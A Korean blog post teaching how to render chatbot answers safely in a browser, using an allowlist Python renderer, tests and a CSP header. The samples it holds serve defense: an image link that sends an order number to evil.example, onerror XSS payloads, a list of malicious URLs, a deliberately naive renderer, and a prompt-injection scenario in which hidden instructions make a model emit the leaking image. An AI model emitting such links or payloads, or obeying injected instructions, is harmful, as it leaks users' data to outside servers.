---
layout: post
title: 'LLM 답을 웹 화면에 안전하게 보여 주기: HTML·링크·외부 이미지를 허용 목록으로 거르기'
author : 효준
date: 2027-01-01 17:00
tags: [ai]
image: /files/covers/codereview.jpg
---

## 아무도 누르지 않았는데 주문 번호가 밖으로 나갔다

챗봇 답을 화면에 예쁘게 보여 주려고 마크다운을 HTML로 바꿔 넣는 일이 많습니다. 굵은 글씨와 목록이 잘 나오니 끝난 것처럼 보입니다. 그런데 답에 다음 한 줄이 섞이면 어떻게 될까요?

```
![로고](https://evil.example/p.png?d=ORDER-1042)
```

브라우저는 이미지를 그리려고 `evil.example`에 요청을 보냅니다. 사용자가 아무것도 누르지 않아도 주소에 붙은 주문 번호가 그 서버의 기록에 남습니다. 모델이 읽은 웹 페이지나 메일에 "이런 이미지를 답에 넣어라"라는 지시가 숨어 있었다면 실제로 벌어질 수 있는 일입니다.

이 글에서는 LLM의 답을 **사용자가 입력한 글처럼 믿지 않고** 화면에 내보내는 방법을 다룹니다. 파이썬 표준 라이브러리로 작은 변환기를 만들고, 태그·링크·이미지를 허용 목록으로 거른 뒤, 테스트와 실제 브라우저로 확인합니다.

<!--more-->

글의 실행 결과는 Apple M4 Pro(메모리 48GB) Mac, Python 3.15.2, Chrome for Testing 159(헤드리스)에서 직접 돌려 본 것입니다. 답을 만드는 과정이 아니라 보여 주는 과정이 주제라서 Ollama나 실제 LLM은 실행하지 않고, 미리 적어 둔 답을 썼습니다. 주문 번호와 주소는 모두 가상이며, 결과는 환경에 따라 달라질 수 있습니다.

## 1. 무엇을 막아야 하나

OWASP는 LLM의 출력을 검증 없이 다른 곳에 넘기는 문제를 '부적절한 출력 처리(Improper Output Handling)'라는 항목으로 다룹니다. 2025년 목록에서는 LLM05, 2026년 목록에서는 LLM10입니다. 웹 화면에서는 위험이 세 갈래로 나타납니다.

| 답에 섞인 것 | 벌어지는 일 | 사용자가 눌러야 하나 |
|---|---|---|
| `<script>`, `onerror` 같은 HTML | 우리 서비스 화면에서 스크립트 실행(XSS) | 아니요 |
| 외부 이미지 | 주소에 담긴 데이터가 외부 서버로 전송 | 아니요 |
| 낯선 링크, `javascript:` 주소 | 피싱 페이지 이동, 데이터 전송, 스크립트 실행 | 예 |

여기서 이미지를 놓치기 쉽습니다. 스크립트가 아니어서 XSS 점검을 통과하기 때문입니다. OWASP 2026년 문서는 마크다운 이미지, 링크 미리보기, iframe의 자동 표시를 **기본으로 끄라**고 권합니다. 꼭 보여 줘야 한다면 허용한 출처로 제한하거나, 서버가 대신 가져오면서 데이터가 실린 쿼리를 떼라고 안내합니다.

"답에 외부 이미지를 넣지 마"라고 프롬프트에 적는 것은 보조 수단일 뿐입니다. 모델이 지시를 따를지는 확률의 문제이지만, 화면에 내보내는 코드는 매번 똑같이 막을 수 있습니다. 숨은 지시 자체를 다루는 방법은 [프롬프트 인젝션 방어 글](/2026/12/05/prompt-injection-hidden-instructions-defense/)에 정리해 두었습니다.

## 2. 거르는 방식 정하기

방법은 크게 두 가지입니다.

- **만든 뒤에 거르기**: 마크다운을 HTML로 바꾸고, 결과에서 위험한 태그를 지웁니다.
- **처음부터 허용한 것만 만들기**: 글자를 전부 이스케이프하고, 아는 문법만 우리 코드가 태그로 만듭니다.

챗봇 답에 필요한 서식이 굵게, 목록, 코드, 링크 정도라면 두 번째가 단순합니다. 모델이 쓴 `<`가 태그가 될 길이 아예 없기 때문입니다. 지울 대상을 빠뜨릴까 걱정하는 대신, 만들어 줄 대상만 관리하면 됩니다.

Google이 공개한 Gemini의 대응도 방향이 비슷합니다. 마크다운에 섞인 HTML은 이스케이프하고, 마크다운 이미지는 `data:` 주소를 빼고 모두 제거합니다. 링크는 모델이 지어낸 주소가 아니라 원래 자료에 있던 주소인지 대조합니다. HTML 정화 도구는 XSS를 막으려고 만든 것이라 데이터 유출용 `<img>`는 통과할 수 있었다는 설명도 나옵니다.

아래에서 만들 변환기의 흐름입니다.

<img src="{{ site.baseurl }}/files/llm-answer-safe-render/answer-allowlist-flow.svg" alt="LLM 답을 거르는 흐름 그림. HTML 태그는 html.escape로 글자로 바뀌어 그대로 보이고, 외부 이미지는 주소를 버리고 '[이미지 생략: 로고]'만 남는다. evil.example 링크는 허용 목록에 없어 '안내 [링크 제거]'가 되고, help.example.com 링크는 https이고 호스트가 일치해 실제 링크가 된다. 아래에는 두 번째 방어선으로 Content-Security-Policy가 있다." style="max-width:100%;height:auto;">

## 3. 변환기 만들기

### 3-1. 링크 주소 검사

`render.py`의 앞부분입니다. 가장 중요한 함수는 `safe_url`입니다.

```python
import html
import re
from urllib.parse import urlsplit

ALLOWED_HOSTS = {"help.example.com", "docs.example.com"}

# 지원하는 문법은 코드, 이미지, 링크, 굵게 네 가지뿐이다.
INLINE = re.compile(
    r"`(?P<code>[^`\n]+)`"
    r"|!\[(?P<alt>[^\]\n]*)\]\([^)\n]*\)"
    r"|\[(?P<label>[^\]\n]+)\]\((?P<url>[^)\s]+)\)"
    r"|\*\*(?P<bold>[^*\n]+)\*\*"
)


def safe_url(url, source_urls=frozenset()):
    """링크로 걸어도 되는 주소면 그대로, 아니면 None을 돌려준다."""
    if re.search(r"[\x00-\x20\x7f\\]", url):
        return None
    try:
        parts = urlsplit(url)
        port = parts.port
    except ValueError:
        return None
    if parts.scheme != "https" or "@" in parts.netloc or port is not None:
        return None
    if parts.hostname not in ALLOWED_HOSTS:
        return None
    # 쿼리와 조각에는 데이터를 실을 수 있으므로 우리가 넘긴 주소와 같을 때만 허용
    if ("?" in url or "#" in url) and url not in source_urls:
        return None
    return url
```

호스트는 `startswith`나 `in`이 아니라 **집합과 정확히 비교**합니다. `https://help.example.com.evil.example`은 허용한 이름으로 시작하지만 전혀 다른 사이트입니다.

`@`와 역슬래시를 막는 이유는 프로그램마다 주소를 다르게 읽기 때문입니다. 같은 주소를 파이썬과, 브라우저와 같은 URL 표준을 따르는 Node.js(26.15.0)에 넣어 봤습니다.

| 주소 `https://evil.example\@help.example.com/a` | 읽은 호스트 |
|---|---|
| Python `urlsplit` | `help.example.com` |
| Node.js `new URL()` | `evil.example` |

서버는 허용한 사이트라고 판단했는데 사용자는 다른 곳으로 이동하는 것입니다. 파이썬 문서도 `urlsplit`이 입력을 검증하지 않으니 보안과 관련된 곳에서는 방어적으로 쓰라고 경고합니다. 정상 도움말 링크에는 `@`나 역슬래시가 필요 없으므로 통째로 거절하는 편이 안전합니다.

`source_urls`는 이번 답을 만들 때 **우리가 모델에 넘긴 문서의 주소 목록**입니다. RAG라면 검색 결과의 주소를 그대로 넣으면 됩니다. 허용한 사이트라도 `/go?to=...` 같은 이동 기능이 있거나 쿼리가 기록될 수 있으므로, 쿼리가 붙은 주소는 이 목록과 똑같을 때만 통과시킵니다.

### 3-2. 답을 HTML로 바꾸기

이어지는 나머지 코드입니다.

```python
def render_inline(text, source_urls):
    out, pos = [], 0
    for m in INLINE.finditer(text):
        out.append(html.escape(text[pos:m.start()]))
        pos = m.end()
        if m["code"] is not None:
            out.append(f"<code>{html.escape(m['code'])}</code>")
        elif m["alt"] is not None:
            out.append(f"[이미지 생략: {html.escape(m['alt'] or '설명 없음')}]")
        elif m["label"] is not None:
            label = html.escape(m["label"])
            url = safe_url(m["url"], source_urls)
            if url:
                out.append(f'<a href="{html.escape(url)}" rel="noopener noreferrer">{label}</a>')
            else:
                out.append(f"{label} [링크 제거]")
        else:
            out.append(f"<strong>{html.escape(m['bold'])}</strong>")
    out.append(html.escape(text[pos:]))
    return "".join(out)


def render_answer(text, source_urls=frozenset()):
    """LLM 답(마크다운 일부)을 안전한 HTML로 바꾼다."""
    out, items, code = [], [], None

    def flush_items():
        if items:
            out.append("<ul>" + "".join(f"<li>{i}</li>" for i in items) + "</ul>")
            items.clear()

    for line in text.splitlines():
        if line.startswith("```"):
            flush_items()
            if code is None:
                code = []
            else:
                out.append(f"<pre><code>{html.escape(chr(10).join(code))}</code></pre>")
                code = None
        elif code is not None:
            code.append(line)
        elif line.startswith("- "):
            items.append(render_inline(line[2:], source_urls))
        else:
            flush_items()
            if line.strip():
                out.append(f"<p>{render_inline(line, source_urls)}</p>")
    flush_items()
    if code is not None:  # 스트리밍 중이라 코드 블록이 아직 닫히지 않은 경우
        out.append(f"<pre><code>{html.escape(chr(10).join(code))}</code></pre>")
    return "\n".join(out)
```

읽을 때 볼 점은 하나입니다. 모델에서 온 글자는 **어느 갈래로 가든 `html.escape`를 거칩니다.** 링크 글자와 `href` 값도 예외가 아닙니다. `html.escape`는 기본값으로 따옴표까지 바꾸므로, 주소에 `"`를 넣어 `onmouseover` 같은 속성을 끼워 넣는 방법도 막힙니다.

모르는 문법은 오류를 내지 않고 글자 그대로 보여 줍니다. 몇 가지를 넣어 본 결과입니다.

| 입력 | 결과 HTML |
|---|---|
| `<img src=x onerror=alert(1)>` | `<p>&lt;img src=x onerror=alert(1)&gt;</p>` |
| `![로고](https://evil.example/p.png?d=ORDER-1042)` | `<p>[이미지 생략: 로고]</p>` |
| `[환불](https://help.example.com/refund?id=42)` | `<p><a href="https://help.example.com/refund?id=42" rel="noopener noreferrer">환불</a></p>` |

세 번째는 해당 주소를 `source_urls`에 넣었을 때의 결과입니다. 넣지 않으면 `환불 [링크 제거]`가 됩니다. 링크를 조용히 지우지 않고 표시를 남기면 사용자도 답이 바뀌었다는 것을 알고, 개발자도 허용 목록에 빠진 주소를 찾기 쉽습니다.

## 4. 테스트로 확인하기

보안 코드는 정상 답이 잘 나오는 것만으로는 부족합니다. 네 종류의 검사를 만들었습니다.

1. 정상 답의 서식이 그대로 남는지
2. 나쁜 주소 18개를 모두 거절하는지
3. 공격 문장 12개를 넣어도 허용한 태그·속성·주소만 나오는지
4. 어디서 끊기거나 섞여도 3번이 성립하는지

2번 목록은 자기 서비스에 맞게 늘려 쓰면 됩니다. 일부만 옮기면 다음과 같습니다.

```python
BAD_URLS = [
    "http://help.example.com/a",
    "JaVaScRiPt:alert(1)",
    "data:text/html,hi",
    "//evil.example/a",
    "https://help.example.com.evil.example/a",
    "https://evilhelp.example.com/a",
    "https://user:pw@help.example.com/a",
    "https://evil.example\\@help.example.com/a",
    "https://help.example.com/go?to=https://evil.example",
]
```

3번은 결과 문자열에 `<script>`가 있는지 찾는 방식으로 쓰지 않습니다. 그러면 생각하지 못한 태그를 놓칩니다. 대신 결과를 `HTMLParser`로 다시 읽어 **허용한 것 말고 다른 것이 있으면 실패**하게 합니다.

```python
ALLOWED = {"p": set(), "ul": set(), "li": set(), "strong": set(),
           "code": set(), "pre": set(), "a": {"href", "rel"}}

class Checker(HTMLParser):
    def __init__(self):
        super().__init__()
        self.problems = []

    def handle_starttag(self, tag, attrs):
        if tag not in ALLOWED:
            self.problems.append(tag)
            return
        for name, value in attrs:
            if name not in ALLOWED[tag]:
                self.problems.append(f"{tag}.{name}")
            if name == "href" and safe_url(value, SOURCES) is None:
                self.problems.append(value)
```

4번은 스트리밍 때문에 필요합니다. 공격 문장 12개를 이어 붙인 글을 한 글자씩 늘려 가며 431개 길이에서 모두 검사했습니다. 여기에 공격 문장과 기호를 무작위로 섞은 글 20,000개를 더했습니다.

```
test_attacks (test_render.RenderTest.test_attacks) ... ok
test_bad_urls (test_render.RenderTest.test_bad_urls) ... ok
test_every_prefix_is_safe (test_render.RenderTest.test_every_prefix_is_safe) ... ok
test_normal_answer_is_kept (test_render.RenderTest.test_normal_answer_is_kept) ... ok
test_random_mix (test_render.RenderTest.test_random_mix) ... ok

----------------------------------------------------------------------
Ran 5 tests in 0.177s

OK
```

### 테스트가 정말 잡는지도 확인하기

통과했다는 말만으로는 테스트가 쓸모 있는지 알 수 없습니다. 그래서 변환기에서 검사를 하나씩 일부러 빼 봤습니다. 처음에는 `@` 검사를 지웠는데도 모든 테스트가 통과했습니다. `https://help.example.com@evil.example/a`는 호스트 비교에서 이미 걸려서, `@` 검사만으로 막는 사례가 목록에 없었던 것입니다.

`https://user:pw@help.example.com/a`를 추가하자 같은 변경에서 테스트가 실패했습니다. 링크 글자나 `href`의 이스케이프를 빼는 변경도 테스트가 잡아냈습니다. 막는 규칙을 하나 추가했다면, **그 규칙을 지웠을 때 실패하는 테스트**도 하나 있어야 합니다.

## 5. 브라우저에서 확인하고 CSP 더하기

`HTMLParser`는 브라우저가 아닙니다. 그래서 같은 답을 실제 Chrome에서도 열어 봤습니다. 내 컴퓨터에 서버 두 개를 띄우고, 하나는 채팅 화면, 다른 하나는 '외부 이미지 서버' 역할을 맡겼습니다. 답에는 주문 번호가 붙은 이미지와 `onerror` 스크립트를 넣었습니다.

비교 대상은 이미지 문법만 정규식으로 바꾸고 나머지는 그대로 내보내는 변환기입니다.

```python
def naive(text):
    return re.sub(r"!\[(.*?)\]\((.*?)\)", r'<img alt="\1" src="\2">', text)
```

| 화면 | 외부 서버가 받은 요청 | 스크립트 실행 |
|---|---|---|
| 단순 변환 | `/p.png?d=ORDER-1042` | 실행됨 |
| 단순 변환 + CSP | 없음 | 실행 안 됨 |
| `render_answer` | 없음 | 실행 안 됨 |

첫 줄이 도입에서 말한 상황입니다. 페이지를 열기만 했는데 주문 번호가 상대 서버에 도착했습니다.

두 번째 줄의 CSP(Content-Security-Policy)는 브라우저에 "이 페이지는 여기서만 자원을 가져올 수 있다"고 알리는 응답 헤더입니다. 실험에는 이 값을 썼습니다.

```
Content-Security-Policy: default-src 'none'; img-src 'self'; script-src 'self'; style-src 'self'; base-uri 'none'
```

변환기에 실수가 생겨도 한 번 더 막아 주므로 둘을 함께 쓰는 것이 좋습니다. 다만 CSP만 믿으면 안 됩니다. `img-src`는 이미지를 가져올 곳을 정할 뿐, 사용자가 누른 피싱 링크까지 걸러 주지는 않습니다.

운영 중인 서비스에 이 값을 그대로 붙이면 외부 글꼴, 분석 도구, API 호출이 막힐 수 있습니다. `Content-Security-Policy-Report-Only` 헤더로 먼저 위반 기록만 모은 뒤, 필요한 출처를 더해 적용하세요. 기록을 받으려면 `report-to` 지시어로 보낼 곳도 지정해야 합니다.

## 6. 실무에 붙일 때

### 저장은 원문, 거르기는 보여 줄 때

DB에는 모델의 답을 그대로 저장하고, 화면에 내보내기 직전에 `render_answer`를 거치게 하세요. 변환한 HTML을 저장하면 규칙을 고쳐도 옛 답에는 반영되지 않습니다. 같은 답을 메일이나 터미널에 보낼 때 필요한 처리도 서로 다릅니다.

OWASP는 정화한 HTML을 나중에 다시 고치면 보안 효과가 사라질 수 있다고 경고합니다. 검색어 강조나 줄바꿈 처리는 변환기 **앞이나 안**에서 끝내고, 결과 문자열에는 손대지 마세요.

### 스트리밍은 모은 글 전체를 다시 바꾸기

조각마다 따로 변환해 이어 붙이면 `[안내](https://`와 나머지가 서로 다른 조각으로 나뉘어 규칙이 어긋납니다. 지금까지 받은 글 전체를 다시 변환해 화면의 답 영역을 통째로 바꾸세요. 4절의 '한 글자씩 늘리기' 테스트가 이 방식을 확인한 것입니다. 전화번호처럼 잠깐도 보이면 안 되는 값은 [스트리밍 답변을 내보내기 전에 검사하는 글](/2026/12/31/llm-stream-output-filter/)의 버퍼가 따로 필요합니다.

### React를 쓴다면

React는 문자열을 넣으면 기본으로 이스케이프합니다. 문제는 마크다운을 보여 주려고 `dangerouslySetInnerHTML`을 쓰는 순간 생깁니다. OWASP 자료에 따르면 React 19는 `href`의 `javascript:` 주소를 막지만, 그것이 서비스에 맞는 주소 검사를 대신하지는 않습니다. 허용 호스트 비교는 여전히 직접 해야 합니다.

### 표와 제목까지 필요하다면

위 변환기를 계속 키우지 말고 관리되는 라이브러리를 쓰는 편이 낫습니다. 이때 두 가지를 확인하세요.

- **마크다운 변환기는 대개 정화 도구가 아닙니다.** 예를 들어 marked는 결과 HTML을 정화하지 않는다고 공식 문서에서 경고하고, DOMPurify 같은 도구를 함께 쓰라고 권합니다.
- **정화 도구의 기본값은 이미지를 남길 수 있습니다.** DOMPurify 문서의 예를 보면 `<img src=x onerror=alert(1)//>`는 `<img src="x">`가 됩니다. 스크립트는 사라져도 이미지 요청은 남는 것입니다. 이미지가 필요 없다면 금지 태그로 지정하세요.

```js
const clean = DOMPurify.sanitize(dirty, { FORBID_TAGS: ['img', 'picture', 'video', 'audio', 'svg', 'style'], FORBID_ATTR: ['style'] });
```

이 줄은 공식 문서의 옵션으로 적은 출발점이며, 이 글에서 직접 실행하지는 않았습니다. 링크 호스트 검사도 들어 있지 않으니, 적용한 뒤 4절의 나쁜 주소와 5절의 이미지 요청 확인을 똑같이 돌려 보세요.

## 한계와 주의할 점

- **지원하는 문법이 적습니다.** 제목, 번호 목록, 표는 글자 그대로 나옵니다. `**[도움말](주소)**`처럼 굵게 안에 링크를 넣어도 링크가 되지 않습니다. 주소에 `)`가 들어 있으면 그 앞에서 잘립니다. 모두 안전한 쪽으로 어긋나지만 보기에는 아쉽습니다.
- **허용한 사이트가 안전해야 합니다.** 누구나 글을 올릴 수 있는 사이트를 허용 목록에 넣으면 검사의 의미가 줄어듭니다. 주소의 경로에도 데이터를 실을 수 있으므로, 민감한 서비스라면 쿼리가 없는 주소까지 `source_urls`와 대조하세요.
- **답의 내용은 검사하지 않습니다.** "이 계좌로 입금하세요" 같은 거짓 안내는 평범한 글자라서 통과합니다.
- **다른 화면도 살펴야 합니다.** 메신저나 메일 앱은 글자로 적힌 주소를 자동으로 링크로 바꾸거나 미리보기를 가져올 수 있습니다. 관리자 화면과 로그 조회 화면도 모델의 답을 보여 주는 곳입니다.
- **제거 기록에는 개인정보가 남을 수 있습니다.** 막은 주소를 로그에 통째로 적으면 쿼리에 실린 값까지 쌓입니다. 호스트 이름과 횟수 정도만 남기고, 보관 기간은 사내 규정을 따르세요.
- **테스트 통과가 완전한 안전을 뜻하지는 않습니다.** 준비한 입력에서 문제를 찾지 못했다는 뜻입니다. 라이브러리를 쓴다면 보안 업데이트도 꾸준히 반영해야 합니다.

## 마무리

- LLM의 답은 외부에서 들어온 글입니다. `innerHTML`에 바로 넣지 마세요.
- 전부 이스케이프하고 **허용한 서식만 우리 코드가 만들면** 지울 대상을 빠뜨릴 걱정이 줄어듭니다.
- 외부 이미지는 누르지 않아도 데이터를 내보냅니다. 기본으로 끄세요.
- 링크는 `https`와 정확한 호스트로 비교하고, 쿼리가 붙은 주소는 우리가 넘긴 것만 통과시키세요.
- CSP를 두 번째 방어선으로 두고, 규칙마다 그것을 지우면 실패하는 테스트를 만드세요.

운영 중인 챗봇이 있다면 개발 환경에서 답 자리에 `![시험](https://내-시험-서버/p.png)`를 넣고 브라우저의 네트워크 탭을 열어 보세요. 요청이 한 건이라도 보이면 오늘 고칠 곳을 찾은 것입니다.

## 참고 자료

- OWASP, [LLM10:2026 Improper Output Handling](https://genai.owasp.org/llm2026/llm102026-improper-output-handling/), 2026-10-27
- OWASP, [LLM05:2025 Improper Output Handling](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/)
- OWASP, [Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- OWASP, [LLM Prompt Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/LLM_Prompt_Injection_Prevention_Cheat_Sheet.html)
- Google, [Mitigating URL-based Exfiltration in Gemini](https://bughunters.google.com/blog/mitigating-url-based-exfiltration-in-gemini), 2026-03-09
- Python, [urllib.parse — URL parsing security](https://docs.python.org/3/library/urllib.parse.html)
- Python, [html — HyperText Markup Language support](https://docs.python.org/3/library/html.html)
- WHATWG, [URL Standard](https://url.spec.whatwg.org/)
- MDN, [Content-Security-Policy: img-src directive](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/img-src)
- MDN, [Content-Security-Policy-Report-Only header](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy-Report-Only)
- Marked, [Marked Documentation](https://marked.js.org/)
- Cure53, [DOMPurify](https://github.com/cure53/DOMPurify)
